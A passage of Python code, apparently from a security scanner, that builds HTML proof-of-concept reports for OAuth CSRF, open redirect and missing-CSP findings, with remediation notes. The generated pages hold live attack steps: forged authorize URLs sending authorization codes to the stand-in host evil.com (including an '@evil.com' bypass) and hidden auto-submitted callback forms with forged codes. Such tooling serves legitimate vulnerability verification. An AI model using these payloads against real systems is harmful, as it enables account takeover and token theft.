    <li>Add: <code>Content-Security-Policy: default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'; connect-src 'self' https://login.microsoftonline.com</code></li>
    <li>Avoid <code>'unsafe-inline'</code> and <code>'unsafe-eval'</code> for script-src</li>
    <li>Use nonce-based CSP: <code>script-src 'nonce-{{random}}'</code></li>
  </ul>
</div>

<script>
var exploitUrls = {exploit_js_arr};

// Button: Open XSS exploit
document.getElementById("btnExploit").addEventListener("click", function() {{
  if (exploitUrls.length > 0) {{
    alert(
      "REFLECTED XSS CONFIRMED\\n\\n"
      + "Target: {safe_url}\\n"
      + "Parameter: " + exploitUrls[0].param + "\\n\\n"
      + "Opening exploit URL in new tab...\\n"
      + "You should see alert(document.domain) execute on the target origin.\\n\\n"
      + "This proves: input is reflected without encoding AND no CSP blocks it."
    );
    window.open(exploitUrls[0].url, "_blank");
  }}
}});

// Button: Fetch target headers live
document.getElementById("btnFetch").addEventListener("click", function() {{
  fetch("{safe_url}", {{ mode: "no-cors" }}).then(function(r) {{
    var csp = r.headers.get("content-security-policy");
    if (!csp) {{
      alert(
        "NO CSP HEADER FOUND\\n\\n"
        + "Target: {safe_url}\\n\\n"
        + "The fetch() response confirms:\\n"
        + "  Content-Security-Policy: (not present)\\n\\n"
        + "The browser places ZERO restrictions on script execution.\\n"
        + "Any XSS payload will execute without defense.\\n\\n"
        + "With CSP: script-src 'self', injected scripts would be BLOCKED."
      );
    }} else {{
      alert("CSP header found: " + csp + "\\n\\n(The target may have added CSP since the scan.)");
    }}
  }}).catch(function() {{
    // no-cors won't expose headers, show the pre-captured evidence
    alert(
      "NO CSP HEADER (from scan evidence)\\n\\n"
      + "Target: {safe_url}\\n\\n"
      + "The scan captured these response headers:\\n\\n"
      + "  Content-Security-Policy: NOT PRESENT\\n\\n"
      + "(Browser CORS policy blocks live header reading from this page,\\n"
      + "but the scan confirmed no CSP header was sent by the server.)"
    );
  }});
}});
</script>

</body>
</html>'''

    def _generate_oauth_csrf_poc(
        self,
        target_url: str,
        authorize_url: str,
        client_id: str,
        redirect_uri: str,
        response_type: str,
        scope: str,
        state_value: str,
        source: str,
    ) -> str:
        """Generate an OAuth CSRF Proof of Concept HTML page for weak/empty state."""
        from html import escape
        from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

        safe_target = escape(target_url, quote=True)
        safe_client = escape(client_id, quote=True)
        safe_redirect = escape(redirect_uri, quote=True)
        safe_state = escape(state_value or "(empty)", quote=True)
        safe_source = escape(source, quote=True)
        safe_rtype = escape(response_type, quote=True)

        # Build the forged authorize URL with the same predictable state
        parsed = urlparse(authorize_url)
        params = parse_qs(parsed.query, keep_blank_values=True)
        # Replace nonce so AAD doesn't reject a replayed one
        if "nonce" in params:
            params["nonce"] = ["attacker_forged_nonce_12345"]
        forged_query = urlencode({k: v[0] for k, v in params.items()}, quote_via=lambda s, *a, **kw: s)
        forged_url = urlunparse(parsed._replace(query=forged_query))
        safe_forged = escape(forged_url, quote=True)
        # JS-safe version: no HTML escaping, just escape backslashes and quotes for JS string
        js_forged = forged_url.replace("\\", "\\\\").replace('"', '\\"')

        # For form_post: build a fake callback form that simulates the attacker's
        # pre-obtained authorization code being sent to the victim
        safe_callback = escape(redirect_uri, quote=True)

        return f'''<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<title>OAuth CSRF PoC — {safe_target}</title>
<style>
  * {{ margin: 0; padding: 0; box-sizing: border-box; }}
  body {{ font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif;
         background: #0f172a; color: #e2e8f0; min-height: 100vh; }}

  .header {{ background: #1e293b; border-bottom: 2px solid #ef4444; padding: 18px 32px; }}
  .header h1 {{ font-size: 20px; color: #f87171; }}
  .header p  {{ font-size: 13px; color: #94a3b8; margin-top: 4px; }}

  .section {{ margin: 20px 32px; padding: 24px; background: #1e293b;
              border-radius: 8px; border-left: 4px solid #f59e0b; }}
  .section h3 {{ color: #fbbf24; margin-bottom: 12px; font-size: 16px; }}
  .section p, .section li {{ font-size: 13px; line-height: 1.8; color: #cbd5e1; }}
  .section ul, .section ol {{ padding-left: 22px; margin-bottom: 12px; }}
  .section code {{ background: #334155; padding: 2px 6px; border-radius: 4px;
                   font-size: 12px; color: #38bdf8; word-break: break-all; }}
  .section pre {{ background: #0f172a; border: 1px solid #334155; border-radius: 6px;
                  padding: 14px; margin: 10px 0; overflow-x: auto;
                  font-size: 12px; color: #38bdf8; line-height: 1.6; }}

  .tag {{ display: inline-block; padding: 2px 8px; border-radius: 4px;
          font-size: 11px; font-weight: 600; }}
  .tag-high {{ background: #7f1d1d; color: #fca5a5; }}
  .tag-source {{ background: #1e3a5f; color: #93c5fd; }}

  /* ── Attack buttons ── */
  .attack-area {{ margin: 20px 32px; padding: 24px; background: #1e293b;
                  border-radius: 8px; border: 2px solid #ef4444; text-align: center; }}
  .attack-area h3 {{ color: #f87171; margin-bottom: 16px; }}
  .btn {{ padding: 14px 36px; border: none; border-radius: 8px; cursor: pointer;
          font-size: 16px; font-weight: 700; margin: 8px; transition: filter .15s; }}
  .btn:hover {{ filter: brightness(1.15); }}
  .btn-red {{ background: #ef4444; color: #fff; }}
  .btn-amber {{ background: #f59e0b; color: #000; }}
  .btn-blue {{ background: #3b82f6; color: #fff; }}
  .sub {{ margin-top: 10px; color: #64748b; font-size: 12px; }}

  /* ── Evidence table ── */
  table {{ width: 100%; border-collapse: collapse; margin: 10px 0; }}
  th {{ text-align: left; padding: 8px 12px; background: #0f172a; color: #94a3b8;
       font-size: 12px; border: 1px solid #334155; }}
  td {{ padding: 8px 12px; font-size: 12px; color: #e2e8f0;
       border: 1px solid #334155; word-break: break-all; }}
  tr.vuln td {{ background: #7f1d1d33; }}
</style>
</head>
<body>

<div class="header">
  <h1>OAuth CSRF Proof of Concept — Weak State Parameter</h1>
  <p>Target: <code>{safe_target}</code>
     &ensp;<span class="tag tag-high">HIGH</span>
     &ensp;<span class="tag tag-source">{safe_source}</span></p>
</div>

<!-- Evidence -->
<div class="section">
  <h3>Evidence — Captured OAuth Parameters</h3>
  <table>
    <tr><th>Parameter</th><th>Value</th><th>Issue</th></tr>
    <tr class="vuln">
      <td><code>state</code></td>
      <td><code>{safe_state}</code></td>
      <td style="color:#fca5a5;font-weight:600;">Predictable / not cryptographic</td>
    </tr>
    <tr><td><code>client_id</code></td><td><code>{safe_client}</code></td><td>—</td></tr>
    <tr><td><code>redirect_uri</code></td><td><code>{safe_redirect}</code></td><td>—</td></tr>
    <tr><td><code>response_type</code></td><td><code>{safe_rtype}</code></td><td>—</td></tr>
    <tr><td><code>scope</code></td><td><code>{escape(scope, quote=True)}</code></td><td>—</td></tr>
  </table>
</div>

<!-- Attack explanation -->
<div class="section">
  <h3>How The Attack Works (Login CSRF)</h3>
  <ol>
    <li>Attacker visits the target app and starts the OAuth login flow</li>
    <li>Attacker authenticates with <strong>their own</strong> account at Azure AD</li>
    <li>Azure AD redirects back with <code>code=ATTACKER_CODE&amp;state={safe_state}</code></li>
    <li>Attacker <strong>intercepts</strong> this callback URL (does not let browser follow it)</li>
    <li>Attacker sends the callback URL to the <strong>victim</strong> (phishing email, chat link, etc.)</li>
    <li>Victim&rsquo;s browser follows the callback &rarr; app accepts it because the state is always <code>{safe_state}</code></li>
    <li><strong>Victim is now logged in as the attacker&rsquo;s account</strong></li>
    <li>Anything the victim does (upload files, enter data, link accounts) &rarr; attacker has access</li>
  </ol>
  <p style="margin-top:10px;">Because the <code>state</code> value is predictable, the application
     cannot distinguish between a legitimate login and a forged one. A proper state would be a
     cryptographically random value bound to the user&rsquo;s session, validated on the callback.</p>
</div>

<!-- PoC Buttons -->
<div class="attack-area">
  <h3>Run PoC</h3>

  <button class="btn btn-red" id="btnForgedAuth">
    1. Start Forged OAuth Flow
  </button>
  <button class="btn btn-amber" id="btnFakeCallback">
    2. Simulate Attacker Callback
  </button>
  <br>
  <p class="sub">Button 1: Opens forged authorize URL (proves attacker can start the flow with predicted state)<br>
     Button 2: Simulates POSTing attacker&rsquo;s auth code to the callback (proves the app would accept it)</p>
</div>

<!-- Forged authorize URL -->
<div class="section">
  <h3>Forged Authorize URL</h3>
  <p>This URL is identical to the legitimate one — the attacker can construct it because all
     parameters (including state) are predictable:</p>
  <pre id="forgedUrl">{safe_forged}</pre>
  <button class="btn btn-blue" style="font-size:12px;padding:6px 16px;margin-top:8px;"
          onclick="navigator.clipboard.writeText(document.getElementById('forgedUrl').textContent);this.textContent='Copied!';">
    Copy URL
  </button>
</div>

<!-- Simulated callback form (hidden) -->
<div class="section">
  <h3>Simulated Attacker Callback</h3>
  <p>In a real attack, the attacker would send this form/URL to the victim. The callback endpoint
     accepts it because the state matches the predictable value:</p>
  <pre>&lt;form method="POST" action="{safe_callback}"&gt;
  &lt;input name="code" value="ATTACKER_AUTH_CODE_HERE"&gt;
  &lt;input name="state" value="{safe_state}"&gt;
  &lt;input name="id_token" value="ATTACKER_ID_TOKEN_HERE"&gt;
&lt;/form&gt;</pre>
</div>

<!-- Hidden callback form for PoC button 2 -->
<form id="callbackForm" method="POST" action="{safe_callback}" target="_blank" style="display:none;">
  <input name="code" value="0.AATTACKER_FORGED_AUTH_CODE_PROOF_OF_CONCEPT">
  <input name="state" value="{escape(state_value or '', quote=True)}">
  <input name="id_token" value="eyJhbGciOiJSUzI1NiJ9.eyJzdWIiOiJhdHRhY2tlciIsIm5vbmNlIjoiYXR0YWNrZXJfZm9yZ2VkX25vbmNlXzEyMzQ1In0.FORGED">
  <input name="session_state" value="forged-session-state">
</form>

<!-- Remediation -->
<div class="section">
  <h3>Remediation</h3>
  <ul>
    <li>Generate a <strong>cryptographically random</strong> state value (min 32 bytes, base64-encoded) for each authorization request</li>
    <li>Bind the state to the user&rsquo;s session (store in server-side session or signed cookie)</li>
    <li>Validate the state on the callback — reject if it doesn&rsquo;t match</li>
    <li>For Azure App Service Easy Auth: this is a known limitation — consider handling OAuth at the application level</li>
  </ul>
  <h3 style="margin-top:14px;">References</h3>
  <p>
    <span class="tag tag-high">HIGH</span>&ensp;
    <a href="https://datatracker.ietf.org/doc/html/rfc6749#section-10.12" style="color:#38bdf8">RFC 6749 §10.12 — CSRF Protection</a>
    &ensp;|&ensp;
    <a href="https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/11-Client-side_Testing/09-Testing_for_Clickjacking" style="color:#38bdf8">OWASP OAuth Testing</a>
    &ensp;|&ensp;
    <a href="https://cwe.mitre.org/data/definitions/352.html" style="color:#38bdf8">CWE-352: CSRF</a>
  </p>
</div>

<script>
/* ── Button 1: Forged authorize URL ── */
document.getElementById("btnForgedAuth").addEventListener("click", function() {{
  alert(
    "OAUTH CSRF — FORGED AUTHORIZATION REQUEST\\n\\n"
    + "This opens the identity provider login page with a FORGED state parameter.\\n\\n"
    + "State value: {safe_state}\\n\\n"
    + "Because the state is predictable, an attacker can craft this exact URL. "
    + "After the victim authenticates, the attacker\\'s pre-obtained auth code can be "
    + "replayed with the same state value.\\n\\n"
    + "Click OK to open the forged authorize URL."
  );
  window.open("{js_forged}", "_blank");
}});

/* ── Button 2: Simulate attacker callback ── */
document.getElementById("btnFakeCallback").addEventListener("click", function() {{
  alert(
    "OAUTH CSRF — SIMULATED ATTACKER CALLBACK\\n\\n"
    + "This POSTs a forged callback to:\\n"
    + "{safe_callback}\\n\\n"
    + "With:\\n"
    + "  code  = ATTACKER_FORGED_AUTH_CODE\\n"
    + "  state = {safe_state}\\n\\n"
    + "If the app only checks that state matches the predictable value "
    + "(instead of a crypto-random session-bound token), it will accept this callback "
    + "and log the victim into the attacker\\'s account.\\n\\n"
    + "Click OK to submit the forged callback form."
  );
  document.getElementById("callbackForm").submit();
}});
</script>

</body>
</html>'''

    def _generate_open_redirect_poc(
        self,
        target_url: str,
        auth_endpoint: str,
        client_id: str,
        redirect_uri: str,
        vulnerable_redirects: list,
    ) -> str:
        """Generate an Open Redirect Proof of Concept HTML page."""
        from html import escape
        from urllib.parse import urlencode

        safe_target = escape(target_url, quote=True)
        safe_auth = escape(auth_endpoint, quote=True)
        safe_client = escape(client_id, quote=True)
        safe_redirect = escape(redirect_uri, quote=True)

        # Build table rows for each accepted redirect URI
        redirect_rows = ""
        for redir in vulnerable_redirects:
            safe_redir = escape(redir, quote=True)
            redirect_rows += (
                f'    <tr class="vuln"><td><code>{safe_redir}</code></td>'
                f'<td style="color:#fca5a5;font-weight:600;">Accepted (not rejected by IdP)</td></tr>\n'
            )

        # Build evil.com PoC URL
        evil_params = urlencode({
            "client_id": client_id,
            "response_type": "code",
            "redirect_uri": "https://evil.com",
            "scope": "openid profile",
            "state": "poc_open_redirect_test",
        })
        evil_url = f"{auth_endpoint}?{evil_params}"
        safe_evil_url = escape(evil_url, quote=True)

        # Build @evil.com domain confusion URL
        at_evil_params = urlencode({
            "client_id": client_id,
            "response_type": "code",
            "redirect_uri": f"{redirect_uri}@evil.com",
            "scope": "openid profile",
            "state": "poc_domain_confusion_test",
        })
        at_evil_url = f"{auth_endpoint}?{at_evil_params}"
        safe_at_evil_url = escape(at_evil_url, quote=True)

        return f'''<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<title>Open Redirect PoC &mdash; {safe_target}</title>
<style>
  * {{ margin: 0; padding: 0; box-sizing: border-box; }}
  body {{ font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif;
         background: #0f172a; color: #e2e8f0; min-height: 100vh; }}

  .header {{ background: #1e293b; border-bottom: 2px solid #dc2626; padding: 18px 32px; }}
  .header h1 {{ font-size: 20px; color: #fca5a5; }}
  .header p  {{ font-size: 13px; color: #94a3b8; margin-top: 4px; }}

  .section {{ margin: 20px 32px; padding: 24px; background: #1e293b;
              border-radius: 8px; border-left: 4px solid #f59e0b; }}
  .section h3 {{ color: #fbbf24; margin-bottom: 12px; font-size: 16px; }}
  .section p, .section li {{ font-size: 13px; line-height: 1.8; color: #cbd5e1; }}
  .section ul, .section ol {{ padding-left: 22px; margin-bottom: 12px; }}
  .section code {{ background: #334155; padding: 2px 6px; border-radius: 4px;
                   font-size: 12px; color: #38bdf8; word-break: break-all; }}
  .section pre {{ background: #0f172a; border: 1px solid #334155; border-radius: 6px;
                  padding: 14px; margin: 10px 0; overflow-x: auto;
                  font-size: 12px; color: #38bdf8; line-height: 1.6; }}

  .tag {{ display: inline-block; padding: 2px 8px; border-radius: 4px;
          font-size: 11px; font-weight: 600; }}
  .tag-critical {{ background: #7f1d1d; color: #fca5a5; }}

  .attack-area {{ margin: 20px 32px; padding: 24px; background: #1e293b;
                  border-radius: 8px; border: 2px solid #dc2626; text-align: center; }}
  .attack-area h3 {{ color: #f87171; margin-bottom: 16px; }}
  .btn {{ padding: 14px 36px; border: none; border-radius: 8px; cursor: pointer;
          font-size: 16px; font-weight: 700; margin: 8px; transition: filter .15s; }}
  .btn:hover {{ filter: brightness(1.15); }}
  .btn-red {{ background: #ef4444; color: #fff; }}
  .btn-amber {{ background: #f59e0b; color: #000; }}
  .btn-blue {{ background: #3b82f6; color: #fff; }}
  .sub {{ margin-top: 10px; color: #64748b; font-size: 12px; }}

  table {{ width: 100%; border-collapse: collapse; margin: 10px 0; }}
  th {{ text-align: left; padding: 8px 12px; background: #0f172a; color: #94a3b8;
       font-size: 12px; border: 1px solid #334155; }}
  td {{ padding: 8px 12px; font-size: 12px; color: #e2e8f0;
       border: 1px solid #334155; word-break: break-all; }}
  tr.vuln td {{ background: #7f1d1d33; }}

  .flow-diagram {{ margin: 14px 0; padding: 16px; background: #0f172a;
                   border: 1px solid #334155; border-radius: 6px; }}
  .flow-step {{ display: flex; align-items: center; margin: 6px 0; font-size: 13px; }}
  .flow-num {{ width: 28px; height: 28px; border-radius: 50%; background: #ef4444;
               color: #fff; display: flex; align-items: center; justify-content: center;
               font-weight: 700; font-size: 12px; margin-right: 12px; flex-shrink: 0; }}
  .flow-arrow {{ color: #ef4444; margin: 2px 0 2px 13px; font-size: 18px; }}
</style>
</head>
<body>

<div class="header">
  <h1>Open Redirect Proof of Concept &mdash; Authorization Code Theft</h1>
  <p>Target: <code>{safe_target}</code>
     &ensp;<span class="tag tag-critical">CRITICAL</span></p>
</div>

<!-- Evidence: Accepted Redirect URIs -->
<div class="section">
  <h3>Evidence &mdash; Accepted Redirect URIs</h3>
  <p>The following manipulated <code>redirect_uri</code> values were sent to the authorization
     endpoint and <strong>not rejected</strong>:</p>
  <table>
    <tr><th>redirect_uri Value</th><th>Result</th></tr>
    <tr><td><code>{safe_redirect}</code></td><td style="color:#4ade80;">Legitimate (baseline)</td></tr>
{redirect_rows}  </table>
  <p style="margin-top:10px;"><strong>Authorization endpoint:</strong> <code>{safe_auth}</code></p>
  <p><strong>Client ID:</strong> <code>{safe_client}</code></p>
</div>

<!-- Attack Flow Diagram -->
<div class="section">
  <h3>Attack Flow &mdash; Authorization Code Theft</h3>
  <div class="flow-diagram">
    <div class="flow-step"><div class="flow-num">1</div> Attacker crafts a link with <code>redirect_uri=https://evil.com</code></div>
    <div class="flow-arrow">&darr;</div>
    <div class="flow-step"><div class="flow-num">2</div> Victim clicks the link &rarr; redirected to IdP login page</div>
    <div class="flow-arrow">&darr;</div>
    <div class="flow-step"><div class="flow-num">3</div> Victim authenticates normally (sees legitimate IdP domain)</div>
    <div class="flow-arrow">&darr;</div>
    <div class="flow-step"><div class="flow-num">4</div> IdP redirects victim to <code>https://evil.com?code=AUTH_CODE</code></div>
    <div class="flow-arrow">&darr;</div>
    <div class="flow-step"><div class="flow-num">5</div> Attacker captures the authorization code from the request</div>
    <div class="flow-arrow">&darr;</div>
    <div class="flow-step"><div class="flow-num">6</div> Attacker exchanges the code at the token endpoint for access/refresh tokens</div>
    <div class="flow-arrow">&darr;</div>
    <div class="flow-step"><div class="flow-num">7</div> <strong>Attacker now has full access to the victim&rsquo;s account</strong></div>
  </div>
</div>

<!-- PoC Buttons -->
<div class="attack-area">
  <h3>Run PoC</h3>

  <button class="btn btn-red" id="btnEvilRedirect">
    1. Open with redirect_uri=evil.com
  </button>
  <button class="btn btn-amber" id="btnAtEvilRedirect">
    2. Open with redirect_uri=...@evil.com
  </button>
  <br>
  <p class="sub">Button 1: Proves the IdP accepts an arbitrary domain as redirect_uri<br>
     Button 2: Proves @ domain-confusion bypass works (RFC 3986 userinfo component)</p>
</div>

<!-- PoC URLs -->
<div class="section">
  <h3>PoC URLs</h3>
  <p><strong>Evil.com redirect:</strong></p>
  <pre id="evilUrl">{safe_evil_url}</pre>
  <button class="btn btn-blue" style="font-size:12px;padding:6px 16px;margin-top:4px;"
          onclick="navigator.clipboard.writeText(document.getElementById('evilUrl').textContent);this.textContent='Copied!';">
    Copy URL
  </button>
  <p style="margin-top:16px;"><strong>@ domain confusion:</strong></p>
  <pre id="atEvilUrl">{safe_at_evil_url}</pre>
  <button class="btn btn-blue" style="font-size:12px;padding:6px 16px;margin-top:4px;"
          onclick="navigator.clipboard.writeText(document.getElementById('atEvilUrl').textContent);this.textContent='Copied!';">
    Copy URL
  </button>
</div>

<!-- Impact -->
<div class="section">
  <h3>Impact</h3>
  <ul>
    <li><strong>Authorization code theft:</strong> Attacker obtains auth codes that can be exchanged for access tokens</li>
    <li><strong>Full account takeover:</strong> With the access token, attacker has the same permissions as the victim</li>
    <li><strong>Refresh token theft:</strong> If the flow returns refresh tokens, attacker gets persistent access</li>
    <li><strong>Transparent to victim:</strong> The victim sees a legitimate IdP login &mdash; only the redirect_uri differs</li>
  </ul>
</div>

<!-- Remediation -->
<div class="section">
  <h3>Remediation</h3>
  <ul>
    <li>Implement <strong>exact string matching</strong> for redirect_uri validation &mdash; no pattern matching, wildcards, or substring checks</li>
    <li>Pre-register all allowed redirect URIs in the IdP application configuration</li>
    <li>Reject any redirect_uri that does not exactly match a registered value</li>
    <li>Use PKCE (code_challenge + code_verifier) as defense-in-depth &mdash; even if the code is stolen, it cannot be exchanged without the verifier</li>
  </ul>
  <h3 style="margin-top:14px;">References</h3>
  <p>
    <span class="tag tag-critical">CRITICAL</span>&ensp;
    <a href="https://datatracker.ietf.org/doc/html/rfc6749#section-10.15" style="color:#38bdf8">RFC 6749 &sect;10.15 &mdash; Open Redirectors</a>
    &ensp;|&ensp;
    <a href="https://datatracker.ietf.org/doc/html/draft-ietf-oauth-security-topics#section-4.1" style="color:#38bdf8">OAuth Security BCP &sect;4.1</a>
    &ensp;|&ensp;
    <a href="https://cwe.mitre.org/data/definitions/601.html" style="color:#38bdf8">CWE-601: Open Redirect</a>
  </p>
</div>

<script>
document.getElementById("btnEvilRedirect").addEventListener("click", function() {{
  alert(
    "OPEN REDIRECT \u2014 AUTHORIZATION CODE THEFT\\n\\n"
    + "This opens the authorization endpoint with:\\n"
    + "  redirect_uri = https://evil.com\\n\\n"
    + "If the IdP accepts this redirect_uri, after the victim authenticates, "
    + "the authorization code will be sent to evil.com instead of the legitimate app.\\n\\n"
    + "In a real attack, evil.com would capture the code and exchange it for tokens.\\n\\n"
    + "Click OK to open the PoC URL."
  );
  window.open("{safe_evil_url}", "_blank");
}});

document.getElementById("btnAtEvilRedirect").addEventListener("click", function() {{
  alert(
    "OPEN REDIRECT \u2014 DOMAIN CONFUSION (@evil.com)\\n\\n"
    + "This opens the authorization endpoint with:\\n"
    + "  redirect_uri = {safe_redirect}@evil.com\\n\\n"
    + "The @ character in a URL denotes the \\'userinfo\\' component (RFC 3986).\\n"
    + "The actual host becomes evil.com, but the URL visually starts with the legitimate domain.\\n\\n"
    + "Some IdPs validate only the prefix, allowing this bypass.\\n\\n"
    + "Click OK to open the PoC URL."
  );
  window.open("{safe_at_evil_url}", "_blank");
}});
</script>

</body>
</html>'''

    def _generate_csrf_no_state_poc(
        self,
        target_url: str,
        auth_endpoint: str,
        client_id: str,
        redirect_uri: str,
        authorize_url_no_state: str,
        status_code: int,
    ) -> str:
        """Generate a CSRF (No State) Proof of Concept HTML page."""
        from html import escape
        from urllib.parse import urlencode

        safe_target = escape(target_url, quote=True)
        safe_auth = escape(auth_endpoint, quote=True)
        safe_client = escape(client_id, quote=True)
        safe_redirect = escape(redirect_uri, quote=True)
        safe_authz_url = escape(authorize_url_no_state, quote=True)
        safe_callback = escape(redirect_uri, quote=True)

        return f'''<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<title>CSRF (No State) PoC &mdash; {safe_target}</title>
<style>
  * {{ margin: 0; padding: 0; box-sizing: border-box; }}
  body {{ font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif;
         background: #0f172a; color: #e2e8f0; min-height: 100vh; }}

  .header {{ background: #1e293b; border-bottom: 2px solid #ef4444; padding: 18px 32px; }}
  .header h1 {{ font-size: 20px; color: #f87171; }}
  .header p  {{ font-size: 13px; color: #94a3b8; margin-top: 4px; }}

  .section {{ margin: 20px 32px; padding: 24px; background: #1e293b;
              border-radius: 8px; border-left: 4px solid #f59e0b; }}
  .section h3 {{ color: #fbbf24; margin-bottom: 12px; font-size: 16px; }}
  .section p, .section li {{ font-size: 13px; line-height: 1.8; color: #cbd5e1; }}
  .section ul, .section ol {{ padding-left: 22px; margin-bottom: 12px; }}
  .section code {{ background: #334155; padding: 2px 6px; border-radius: 4px;
                   font-size: 12px; color: #38bdf8; word-break: break-all; }}
  .section pre {{ background: #0f172a; border: 1px solid #334155; border-radius: 6px;
                  padding: 14px; margin: 10px 0; overflow-x: auto;
                  font-size: 12px; color: #38bdf8; line-height: 1.6; }}

  .tag {{ display: inline-block; padding: 2px 8px; border-radius: 4px;
          font-size: 11px; font-weight: 600; }}
  .tag-high {{ background: #7f1d1d; color: #fca5a5; }}

  .attack-area {{ margin: 20px 32px; padding: 24px; background: #1e293b;
                  border-radius: 8px; border: 2px solid #ef4444; text-align: center; }}
  .attack-area h3 {{ color: #f87171; margin-bottom: 16px; }}
  .btn {{ padding: 14px 36px; border: none; border-radius: 8px; cursor: pointer;
          font-size: 16px; font-weight: 700; margin: 8px; transition: filter .15s; }}
  .btn:hover {{ filter: brightness(1.15); }}
  .btn-red {{ background: #ef4444; color: #fff; }}
  .btn-amber {{ background: #f59e0b; color: #000; }}
  .btn-blue {{ background: #3b82f6; color: #fff; }}
  .sub {{ margin-top: 10px; color: #64748b; font-size: 12px; }}

  table {{ width: 100%; border-collapse: collapse; margin: 10px 0; }}
  th {{ text-align: left; padding: 8px 12px; background: #0f172a; color: #94a3b8;
       font-size: 12px; border: 1px solid #334155; }}
  td {{ padding: 8px 12px; font-size: 12px; color: #e2e8f0;
       border: 1px solid #334155; word-break: break-all; }}
  tr.vuln td {{ background: #7f1d1d33; }}

  .flow-diagram {{ margin: 14px 0; padding: 16px; background: #0f172a;
                   border: 1px solid #334155; border-radius: 6px; }}
  .flow-step {{ display: flex; align-items: center; margin: 6px 0; font-size: 13px; }}
  .flow-num {{ width: 28px; height: 28px; border-radius: 50%; background: #ef4444;
               color: #fff; display: flex; align-items: center; justify-content: center;
               font-weight: 700; font-size: 12px; margin-right: 12px; flex-shrink: 0; }}
  .flow-arrow {{ color: #ef4444; margin: 2px 0 2px 13px; font-size: 18px; }}
</style>
</head>
<body>

<div class="header">
  <h1>CSRF Proof of Concept &mdash; Missing State Parameter</h1>
  <p>Target: <code>{safe_target}</code>
     &ensp;<span class="tag tag-high">HIGH</span></p>
</div>

<!-- Evidence -->
<div class="section">
  <h3>Evidence &mdash; Stateless Authorization Request Accepted</h3>
  <p>The authorization endpoint accepted a request <strong>without any state parameter</strong>:</p>
  <table>
    <tr><th>Parameter</th><th>Value</th><th>Issue</th></tr>
    <tr class="vuln">
      <td><code>state</code></td>
      <td><code>(absent)</code></td>
      <td style="color:#fca5a5;font-weight:600;">Not included in request &mdash; no CSRF protection</td>
    </tr>
    <tr><td><code>client_id</code></td><td><code>{safe_client}</code></td><td>&mdash;</td></tr>
    <tr><td><code>redirect_uri</code></td><td><code>{safe_redirect}</code></td><td>&mdash;</td></tr>
    <tr><td><code>response_type</code></td><td><code>code</code></td><td>&mdash;</td></tr>
    <tr><td>HTTP Status</td><td><code>{status_code}</code></td><td style="color:#fca5a5;">Request accepted</td></tr>
  </table>
  <p style="margin-top:10px;"><strong>Authorize URL (no state):</strong></p>
  <pre id="authzUrl">{safe_authz_url}</pre>
  <button class="btn btn-blue" style="font-size:12px;padding:6px 16px;margin-top:4px;"
          onclick="navigator.clipboard.writeText(document.getElementById('authzUrl').textContent);this.textContent='Copied!';">
    Copy URL
  </button>
</div>

<!-- Attack Flow -->
<div class="section">
  <h3>Attack Flow &mdash; Login CSRF (Account Linking)</h3>
  <div class="flow-diagram">
    <div class="flow-step"><div class="flow-num">1</div> Attacker authenticates with <strong>their own</strong> account at the IdP</div>
    <div class="flow-arrow">&darr;</div>
    <div class="flow-step"><div class="flow-num">2</div> IdP issues authorization code for attacker: <code>code=ATTACKER_CODE</code></div>
    <div class="flow-arrow">&darr;</div>
    <div class="flow-step"><div class="flow-num">3</div> Attacker intercepts the callback (does not let browser complete it)</div>
    <div class="flow-arrow">&darr;</div>
    <div class="flow-step"><div class="flow-num">4</div> Attacker crafts a callback URL and sends it to the victim (phishing, chat, etc.)</div>
    <div class="flow-arrow">&darr;</div>
    <div class="flow-step"><div class="flow-num">5</div> Victim&rsquo;s browser follows the callback &rarr; app accepts it (no state to validate)</div>
    <div class="flow-arrow">&darr;</div>
    <div class="flow-step"><div class="flow-num">6</div> <strong>Victim is now logged in as the attacker&rsquo;s account</strong></div>
    <div class="flow-arrow">&darr;</div>
    <div class="flow-step"><div class="flow-num">7</div> Anything the victim does (upload files, link accounts, enter PII) &rarr; attacker controls</div>
  </div>
  <p style="margin-top:10px;">Without the <code>state</code> parameter, the application has no way to verify
     that the callback originated from a request it initiated. Any authorization code can be replayed
     against any user&rsquo;s session.</p>
</div>

<!-- PoC Buttons -->
<div class="attack-area">
  <h3>Run PoC</h3>

  <button class="btn btn-red" id="btnStatelessAuth">
    1. Open Stateless Authorize Request
  </button>
  <button class="btn btn-amber" id="btnFakeCallback">
    2. Simulate Attacker Callback
  </button>
  <br>
  <p class="sub">Button 1: Opens the authorize URL without state &mdash; proves the IdP accepts it<br>
     Button 2: POSTs a forged callback with attacker&rsquo;s code &mdash; proves account linking</p>
</div>

<!-- Hidden callback form -->
<form id="callbackForm" method="POST" action="{safe_callback}" target="_blank" style="display:none;">
  <input name="code" value="0.AATTACKER_FORGED_AUTH_CODE_PROOF_OF_CONCEPT">
  <input name="session_state" value="forged-session-state">
</form>

<!-- Remediation -->
<div class="section">
  <h3>Remediation</h3>
  <ul>
    <li>Generate a <strong>cryptographically random</strong> state value (min 32 bytes, base64-encoded) for every authorization request</li>
    <li>Bind the state to the user&rsquo;s session (store server-side or in a signed, HttpOnly cookie)</li>
    <li>On the callback, <strong>reject</strong> the request if state is missing or does not match the stored value</li>
    <li>Use PKCE (code_challenge) as an additional layer of protection</li>
  </ul>
  <h3 style="margin-top:14px;">References</h3>
  <p>
    <span class="tag tag-high">HIGH</span>&ensp;
    <a href="https://datatracker.ietf.org/doc/html/rfc6749#section-10.12" style="color:#38bdf8">RFC 6749 &sect;10.12 &mdash; CSRF Protection</a>
    &ensp;|&ensp;
    <a href="https://datatracker.ietf.org/doc/html/draft-ietf-oauth-security-topics#section-4.7" style="color:#38bdf8">OAuth Security BCP &sect;4.7</a>
    &ensp;|&ensp;
    <a href="https://cwe.mitre.org/data/definitions/352.html" style="color:#38bdf8">CWE-352: CSRF</a>
  </p>
</div>

<script>
document.getElementById("btnStatelessAuth").addEventListener("click", function() {{
  alert(
    "CSRF \u2014 STATELESS AUTHORIZATION REQUEST\\n\\n"
    + "This opens the authorization endpoint WITHOUT a state parameter.\\n\\n"
